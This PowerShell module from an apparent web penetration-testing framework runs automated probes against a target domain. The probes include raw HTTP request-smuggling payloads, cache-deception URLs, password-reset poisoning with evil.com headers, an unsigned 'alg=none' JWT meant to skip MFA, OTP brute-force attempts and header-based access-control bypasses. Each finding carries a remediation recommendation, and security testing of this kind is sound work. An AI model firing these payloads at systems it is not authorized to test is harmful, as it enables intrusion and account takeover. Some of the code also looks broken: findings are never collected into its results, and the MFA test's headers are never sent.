#requires -Version 5.1
# PEN Framework - Advanced Web Module (HTTP Smuggling, Cache Deception, Password Reset, 2FA, Banner Grab, UDP)

function Start-WebAdvancedScan {
    param([string]$Domain, [string]$Url = "https://$Domain")
    Write-Log "Starting advanced web testing on $Domain" "Cyan" "*"
    $results = @()
    $results += Invoke-HTTPRequestSmuggling -Domain $Domain
    $results += Invoke-CacheDeception -Domain $Domain
    $results += Invoke-PasswordResetPoison -Domain $Domain
    $results += Invoke-MFABypass -Domain $Domain
    $results += Invoke-BannerGrab -Domain $Domain
    $results += Invoke-UDPScan -Domain $Domain
    $results += Invoke-HTTPMethodOverride -Domain $Domain
    $results += Invoke-H2CMultiplexing -Domain $Domain
    Write-Log "Advanced web scan complete - $($results.Count) findings" "Green" "*"
    return $results
}

function Invoke-HTTPRequestSmuggling {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing HTTP Request Smuggling..." "Yellow" "*"
    $smuggleTests = @(
        @{name="CL.TE"; req="POST / HTTP/1.1`r`nHost: $Domain`r`nContent-Length: 44`r`nTransfer-Encoding: chunked`r`n`r`n0`r`n`r`nGET /404 HTTP/1.1`r`nHost: $Domain`r`n`r`n"},
        @{name="TE.CL"; req="POST / HTTP/1.1`r`nHost: $Domain`r`nContent-Length: 4`r`nTransfer-Encoding: chunked`r`n`r`n5c`r`nGPOST / HTTP/1.1`r`nContent-Length: 15`r`n`r`n0`r`n`r`n"},
        @{name="TE.TE (obfuscated)"; req="POST / HTTP/1.1`r`nHost: $Domain`r`nContent-Length: 4`r`nTransfer-Encoding: chunked`r`nTransfer-encoding: x`r`n`r`n5c`r`nGPOST / HTTP/1.1`r`nContent-Length: 15`r`n`r`n0`r`n`r`n"},
        @{name="CL.0"; req="GET /404 HTTP/1.1`r`nHost: $Domain`r`nContent-Length: 0`r`nTransfer-Encoding: chunked`r`n`r`n"}
    )

    $ports = @(80, 443, 8080, 8443)
    foreach ($port in $ports) {
        $hostname = $Domain
        $isSSL = ($port -eq 443 -or $port -eq 8443)
        foreach ($test in $smuggleTests) {
            $rawReq = $test.req
            try {
                $socket = New-Object System.Net.Sockets.TcpClient
                $async = $socket.BeginConnect($hostname, $port, $null, $null)
                if (-not $async.AsyncWaitHandle.WaitOne(5000, $false)) { $socket.Close(); continue }
                $socket.EndConnect($async) | Out-Null
                $stream = $socket.GetStream()
                if ($isSSL) {
                    $ssl = New-Object System.Net.Security.SslStream($stream, $false, { $true })
                    $ssl.AuthenticateAsClient($hostname)
                    $writer = New-Object System.IO.StreamWriter($ssl)
                    $reader = New-Object System.IO.StreamReader($ssl)
                } else {
                    $writer = New-Object System.IO.StreamWriter($stream)
                    $reader = New-Object System.IO.StreamReader($stream)
                }
                $writer.Write($rawReq)
                $writer.Flush()
                Start-Sleep -Milliseconds 1500
                $resp = $reader.ReadToEnd()
                $writer.Close(); $reader.Close(); $socket.Close()
                if ($resp -match 'HTTP/1\.1 404' -or $resp -match 'GPOST|HTTP/1\.\d \d{3}.*404') {
                    Add-Finding -Type "Smuggle/" -Severity "Critical" -Domain $Domain -Url "${baseUrl}:${port}" -Finding "HTTP Request Smuggling: $($test.name)" -Detail "Confirmed smuggling via $($test.name) on port $port. Server desynchronized and reflected smuggled request." -Recommendation "Disable HTTP keep-alive, update reverse proxy, use HTTP/2." -Confidence 90
                    Write-Log "  [SMUGGLE] $($test.name) confirmed on :$port" "Red" "!"
                } elseif ($resp -match 'GPOST|unrecognized|invalid method') {
                    Add-Finding -Type "Smuggle/" -Severity "High" -Domain $Domain -Url "${baseUrl}:${port}" -Finding "Possible HTTP Request Smuggling: $($test.name)" -Detail "Server responded to smuggled method GPOST on port $port. Possible desync." -Recommendation "Investigate reverse proxy configuration." -Confidence 65
                    Write-Log "  [SMUGGLE] Possible $($test.name) on :$port" "Yellow" "!"
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-CacheDeception {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing Web Cache Deception..." "Yellow" "*"
    $sensitivePaths = @("/profile", "/account", "/settings", "/dashboard", "/api/user", "/api/profile", "/api/account", "/api/orders", "/api/transactions", "/api/balance", "/admin", "/user/profile", "/user/settings", "/order/history", "/payment/methods", "/documents", "/invoices", "/messages", "/notifications", "/api/v1/user/profile", "/api/v1/account/details")
    $staticExts = @(".css", ".jpg", ".js", ".png", ".gif", ".svg", ".ico", ".txt", ".json", ".xml", ".pdf", ".html")
    foreach ($path in $sensitivePaths) {
        $testUrl = "$baseUrl$path"
        $normalResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6
        if (-not $normalResp -or $normalResp.Content.Length -lt 50) { continue }
        foreach ($ext in $staticExts) {
            $deceptionUrl = "$testUrl$ext"
            try {
                $deceptionResp = Invoke-WebRequestSafe -Uri $deceptionUrl -Timeout 6
                if ($deceptionResp -and $deceptionResp.Content.Length -gt 50) {
                    $lenDiff = [math]::Abs($deceptionResp.Content.Length - $normalResp.Content.Length)
                    if ($lenDiff -lt ($normalResp.Content.Length * 0.2) -and $deceptionResp.Content -match $normalResp.Content.Substring(0, [math]::Min(100, $normalResp.Content.Length))) {
                        Add-Finding -Type "Cache/" -Severity "High" -Domain $Domain -Url $deceptionUrl -Finding "Web Cache Deception: $path$ext" -Detail "Sensitive path $path returns the same content when accessed as $path$ext. CDN may cache this as a static asset." -Recommendation "Configure CDN to not cache based on extension alone. Set Cache-Control: no-store on sensitive pages." -Confidence 75
                        Write-Log "  [CACHE] Cache deception: $path$ext" "Red" "!"
                        break
                    }
                }
            } catch {}
        }
    }
    return $results
}

function Invoke-PasswordResetPoison {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing password reset poisoning..." "Yellow" "*"
    $resetPaths = @("/forgot", "/forgot-password", "/forgot_password", "/reset", "/reset-password", "/reset_password", "/password/reset", "/password/forgot", "/api/forgot", "/api/reset", "/api/password/reset", "/api/auth/forgot", "/api/auth/reset", "/account/forgot", "/account/reset")
    $poisonHeaders = @(
        @{name="X-Forwarded-Host"; value="evil.com"},
        @{name="X-Forwarded-For"; value="evil.com"},
        @{name="X-Host"; value="evil.com"},
        @{name="Forwarded"; value="host=evil.com"},
        @{name="X-Original-Host"; value="evil.com"},
        @{name="X-Rewrite-URL"; value="evil.com"}
    )
    foreach ($path in $resetPaths) {
        $testUrl = "$baseUrl$path"
        foreach ($ph in $poisonHeaders) {
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Headers @{$ph.name=$ph.value}
                if ($resp -and $resp.Content -match 'evil\.com') {
                    Add-Finding -Type "Auth/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Password Reset Poisoning via $($ph.name)" -Detail "Server reflected '$($ph.name): $($ph.value)' in response at $testUrl. Password reset links may include attacker-controlled host." -Recommendation "Use absolute URLs based on server variables, not host headers. Validate Host header." -Confidence 85
                    Write-Log "  [AUTH] Password reset poisoning via $($ph.name)" "Red" "!"
                }
            } catch {}
        }
        try {
            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body "email=test@$Domain" -ContentType "application/x-www-form-urlencoded"
            if ($resp -and $resp.StatusCode -eq 200) {
                Add-Finding -Type "Auth/" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "Password Reset Endpoint Found" -Detail "Password reset endpoint at $testUrl. Check for user enumeration via timing/response differences." -Recommendation "Return consistent responses for valid/invalid emails. Implement rate limiting." -Confidence 60
                Write-Log "  [AUTH] Password reset: $path" "Yellow" "*"
            }
        } catch {}
    }
    return $results
}

function Invoke-MFABypass {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing MFA/2FA bypass techniques..." "Yellow" "*"
    $mfaPaths = @("/login", "/auth/login", "/api/login", "/api/auth/login", "/2fa", "/mfa", "/verify", "/api/verify", "/api/2fa", "/api/mfa", "/otp", "/api/otp", "/totp", "/api/totp", "/login/2fa", "/login/mfa", "/auth/2fa", "/auth/mfa")
    foreach ($path in $mfaPaths) {
        $testUrl = "$baseUrl$path"
        $bypassTests = @(
            @{desc="Direct access after auth"; headers=@{"Authorization"="Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IlRlc3QiLCJpYXQiOjE1MTYyMzkwMjIsIm1mYV9ieXBhc3NlZCI6dHJ1ZX0."}; origin="/dashboard"},
            @{desc="Password reset bypass"; headers=@{}; body=@{bypass_2fa=$true; skip_mfa=$true} | ConvertTo-Json -Compress; contentType="application/json"}
        )
        foreach ($bt in $bypassTests) {
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 6 -Method POST -Body $bt.body -ContentType $bt.contentType
                if ($resp -and $resp.StatusCode -eq 200 -and $resp.Content -match 'dashboard|welcome|authenticated|success|token|session') {
                    Add-Finding -Type "Auth/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "MFA/2FA Bypass: $($bt.desc)" -Detail "MFA bypass technique '$($bt.desc)' succeeded at $testUrl. 2FA was skipped." -Recommendation "Enforce MFA verification server-side. Do not rely on client-provided MFA status." -Confidence 70
                    Write-Log "  [AUTH] MFA bypass: $($bt.desc)" "Red" "!"
                }
            } catch {}
        }
        try {
            $rapidResp = $null
            for ($i = 0; $i -lt 5; $i++) {
                $rapidResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 3 -Method POST -Body "code=000000" -ContentType "application/x-www-form-urlencoded"
            }
            if ($rapidResp -and $rapidResp.StatusCode -eq 200) {
                Add-Finding -Type "Auth/" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Possible OTP Brute Force / No Rate Limiting on 2FA" -Detail "2FA endpoint $testUrl accepted 5 rapid attempts without rate limiting." -Recommendation "Implement rate limiting on 2FA verification. Use short TOTP windows." -Confidence 65
                Write-Log "  [AUTH] No 2FA rate limiting at $path" "Red" "!"
            }
        } catch {}
    }
    return $results
}

function Invoke-BannerGrab {
    param([string]$Domain)
    $results = @()
    Write-Log "Grabbing service banners..." "Yellow" "*"
    $bannerPorts = @(80, 443, 21, 22, 23, 25, 53, 110, 143, 389, 445, 465, 587, 993, 995, 1433, 1521, 2049, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9090, 27017)
    foreach ($port in $bannerPorts) {
        $banner = $null
        try {
            $client = New-Object System.Net.Sockets.TcpClient
            $async = $client.BeginConnect($Domain, $port, $null, $null)
            if (-not $async.AsyncWaitHandle.WaitOne(3000, $false)) { $client.Close(); continue }
            $client.EndConnect($async) | Out-Null
            $stream = $client.GetStream()
            $stream.ReadTimeout = 2000
            if ($port -eq 443 -or $port -eq 8443) {
                try {
                    $ssl = New-Object System.Net.Security.SslStream($stream, $false, { $true })
                    $ssl.AuthenticateAsClient($Domain)
                    $ssl.WriteTimeout = 2000; $ssl.ReadTimeout = 2000
                    $banner = "SSL/TLS service on port $port"
                    $ssl.Close()
                } catch { $banner = $null }
            } else {
                try {
                    $writer = New-Object System.IO.StreamWriter($stream)
                    $writer.Write("HEAD / HTTP/1.0`r`nHost: $Domain`r`n`r`n")
                    $writer.Flush()
                    Start-Sleep -Milliseconds 300
                    $reader = New-Object System.IO.StreamReader($stream)
                    $banner = $reader.ReadToEnd()
                    if ($banner.Length -gt 500) { $banner = $banner.Substring(0, 500) }
                    $reader.Close(); $writer.Close()
                } catch {
                    try {
                        $reader = New-Object System.IO.StreamReader($stream)
                        $banner = $reader.ReadToEnd()
                        if ($banner.Length -gt 500) { $banner = $banner.Substring(0, 500) }
                        $reader.Close()
                    } catch {}
                }
            }
            $client.Close()
        } catch {}

        if ($banner -and $banner.Trim().Length -gt 5) {
            $serverInfo = ($banner -split "`r`n|`n") | Where-Object { $_ -match '^Server:|^WWW-Authenticate:|SSH|FTP|SMTP' } | Select-Object -First 1
            $display = if ($serverInfo) { $serverInfo.Trim() } else { $banner.Substring(0, [math]::Min(120, $banner.Length)).Trim() }
            Add-Finding -Type "Recon/" -Severity "Info" -Domain $Domain -Url "tcp://${Domain}:${port}" -Finding "Banner: Port $port - $display" -Detail "Service banner on port ${port}: $display" -Recommendation "Disable unnecessary service banners. Use generic server headers." -Confidence 90
            Write-Log "  [BANNER] Port ${port}: $display" "Cyan" "*"
        }
    }
    return $results
}

function Invoke-UDPScan {
    param([string]$Domain)
    $results = @()
    Write-Log "Scanning common UDP services..." "Yellow" "*"
    $udpPorts = @(
        @{port=53; service="DNS"}, @{port=67; service="DHCP"}, @{port=68; service="DHCP"}, @{port=69; service="TFTP"},
        @{port=123; service="NTP"}, @{port=137; service="NetBIOS"}, @{port=138; service="NetBIOS"},
        @{port=161; service="SNMP"}, @{port=162; service="SNMP Trap"}, @{port=389; service="LDAP"},
        @{port=500; service="IKE/IPsec"}, @{port=514; service="Syslog"}, @{port=520; service="RIP"},
        @{port=1434; service="MSSQL"}, @{port=1900; service="SSDP"}, @{port=3702; service="WS-Discovery"},
        @{port=5353; service="mDNS"}, @{port=5683; service="CoAP"}, @{port=11211; service="Memcached"}
    )
    foreach ($up in $udpPorts) {
        $open = Test-UDPPort -Hostname $Domain -Port $up.port -TimeoutMs 2000
        if ($open) {
            Add-Finding -Type "Recon/" -Severity "Medium" -Domain $Domain -Url "udp://$Domain`:$($up.port)" -Finding "UDP Port Open: $($up.port)/$($up.service)" -Detail "UDP port $($up.port) ($($up.service)) is responding on $Domain." -Recommendation "Close unnecessary UDP ports. Restrict SNMP, TFTP, and other UDP services to trusted IPs." -Confidence 70
            Write-Log "  [UDP] Port $($up.port) ($($up.service)) open" "Yellow" "!"
        }
    }
    return $results
}

function Invoke-HTTPMethodOverride {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing HTTP method override / access control bypass..." "Yellow" "*"
    $overridePaths = @("/admin", "/api/admin", "/api/user", "/api/users", "/api/config", "/api/settings", "/api/roles", "/api/permissions", "/api/keys", "/api/secrets", "/api/tokens", "/api/flag", "/api/flag/*", "/internal", "/private", "/restricted", "/debug", "/api/debug", "/api/internal", "/actuator", "/api/actuator", "/swagger", "/api/swagger", "/health", "/api/health", "/env", "/api/env", "/api/v1/admin", "/api/v2/admin")
    $overrideMethods = @("X-HTTP-Method-Override: GET", "X-HTTP-Method-Override: PUT", "X-HTTP-Method-Override: DELETE", "X-HTTP-Method-Override: PATCH", "X-HTTP-Method: GET", "X-HTTP-Method: PUT", "X-Method-Override: GET", "X-Method-Override: DELETE")
    $overrideHeaders = @("X-Original-URL: /admin", "X-Rewrite-URL: /admin", "X-Originating-URL: /admin", "X-Forwarded-For: 127.0.0.1", "X-Real-IP: 127.0.0.1", "X-Originating-IP: 127.0.0.1", "Client-IP: 127.0.0.1", "X-Forwarded-Host: localhost", "X-Forwarded-Proto: https", "X-Auth-Token: admin", "Authorization: Bearer admin", "Cookie: admin=true; admin_session=1", "X-Admin: true", "X-Role: admin", "X-Is-Admin: true")
    foreach ($path in $overridePaths) {
        $testUrl = "$baseUrl$path"
        try {
            $normalResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
            $normalCode = if ($normalResp) { $normalResp.StatusCode } else { 0 }
        } catch { $normalCode = 0 }
        if ($normalCode -eq 403 -or $normalCode -eq 401 -or $normalCode -eq 302 -or $normalCode -eq 0) {
            foreach ($om in $overrideMethods) {
                $hdrName = ($om -split ': ')[0]
                $hdrVal = ($om -split ': ')[1]
                try {
                    $overrideResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5 -Headers @{$hdrName=$hdrVal}
                    $overrideCode = if ($overrideResp) { $overrideResp.StatusCode } else { 0 }
                    if ($overrideCode -eq 200 -and $overrideCode -ne $normalCode) {
                        Add-Finding -Type "Auth/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "HTTP Method Override Bypass: ${hdrName}: ${hdrVal}" -Detail "Path $path returned $normalCode normally but $overrideCode with ${hdrName}: ${hdrVal}. Access control bypassed." -Recommendation "Do not rely on HTTP method override headers for security decisions. Validate authorization independently." -Confidence 80
                        Write-Log "  [AUTH] Method override bypass at $path via $hdrName" "Red" "!"
                        break
                    }
                } catch {}
            }
            if (-not ($overrideCode -eq 200 -and $overrideCode -ne $normalCode)) {
                foreach ($oh in $overrideHeaders) {
                    $hdrName = ($oh -split ': ')[0]
                    $hdrVal = ($oh -split ': ')[1]
                    try {
                        $overrideResp2 = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5 -Headers @{$hdrName=$hdrVal}
                        $overrideCode2 = if ($overrideResp2) { $overrideResp2.StatusCode } else { 0 }
                        if ($overrideCode2 -eq 200 -and $overrideCode2 -ne $normalCode) {
                            Add-Finding -Type "Auth/" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Header-Based Auth Bypass: ${hdrName}: ${hdrVal}" -Detail "Path $path returned $normalCode normally but $overrideCode2 with ${hdrName}: ${hdrVal}. Access control bypassed via header injection." -Recommendation "Do not trust client-supplied headers for authentication/authorization." -Confidence 75
                            Write-Log "  [AUTH] Header bypass at $path via $hdrName" "Red" "!"
                            break
                        }
                    } catch {}
                }
            }
        }
    }
    return $results
}

function Invoke-H2CMultiplexing {
    param([string]$Domain)
    $results = @()
    $baseUrl = "https://$Domain"
    Write-Log "Testing HTTP/2 multiplexing / CVE-2023-44487..." "Yellow" "*"
    try {
        $socket = New-Object System.Net.Sockets.TcpClient
        $async = $socket.BeginConnect($Domain, 443, $null, $null)
        if (-not $async.AsyncWaitHandle.WaitOne(5000, $false)) { $socket.Close(); return $results }
        $socket.EndConnect($async) | Out-Null
        $stream = $socket.GetStream()
        $ssl = New-Object System.Net.Security.SslStream($stream, $false, { $true })
        $ssl.AuthenticateAsClient($Domain)
        $negotiated = $ssl.NegotiatedApplicationProtocol
        $ssl.Close(); $socket.Close()
        if ($negotiated -eq 'h2') {
            Add-Finding -Type "Infra/" -Severity "Info" -Domain $Domain -Url $baseUrl -Finding "HTTP/2 Enabled" -Detail "Server supports HTTP/2 (h2). May be vulnerable to CVE-2023-44487 (HTTP/2 Rapid Reset) or CVE-2019-9511/9518." -Recommendation "Apply latest patches for HTTP/2 DoS vulnerabilities (CVE-2023-44487)." -Confidence 90
            Write-Log "  [INFRA] HTTP/2 (h2) enabled on $Domain" "Yellow" "*"
        }
    } catch {}
    $h2cPaths = @("/", "/api", "/api/health", "/health")
    foreach ($path in $h2cPaths) {
        $testUrl = "$baseUrl$path"
        try {
            $tcp = New-Object System.Net.Sockets.TcpClient
            $async = $tcp.BeginConnect($Domain, 80, $null, $null)
            if (-not $async.AsyncWaitHandle.WaitOne(3000, $false)) { $tcp.Close(); continue }
            $tcp.EndConnect($async) | Out-Null
            $tcpStream = $tcp.GetStream()
            $upgradeReq = "GET $path HTTP/1.1`r`nHost: $Domain`r`nConnection: Upgrade, HTTP2-Settings`r`nUpgrade: h2c`r`nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA`r`n`r`n"
            $writer = New-Object System.IO.StreamWriter($tcpStream)
            $writer.Write($upgradeReq)
            $writer.Flush()
            Start-Sleep -Milliseconds 500
            $reader = New-Object System.IO.StreamReader($tcpStream)
            $upgradeResp = $reader.ReadToEnd()
            $writer.Close(); $reader.Close(); $tcp.Close()
            if ($upgradeResp -match '101|Upgrade: h2c|Switching Protocols') {
                Add-Finding -Type "Infra/" -Severity "High" -Domain $Domain -Url "${baseUrl}:80${path}" -Finding "HTTP/2 Cleartext (h2c) Upgrade Supported" -Detail "Server on port 80 supports h2c upgrade. May allow request smuggling or bypass via HTTP/2." -Recommendation "Disable h2c if not required. Ensure reverse proxy validates HTTP/2 frames." -Confidence 85
                Write-Log "  [INFRA] h2c upgrade supported on port 80" "Red" "!"
            }
        } catch {}
    }
    return $results
}

$global:SOWebAdvLoaded = $true
Write-Log "Web Advanced module loaded" -Color "Green"
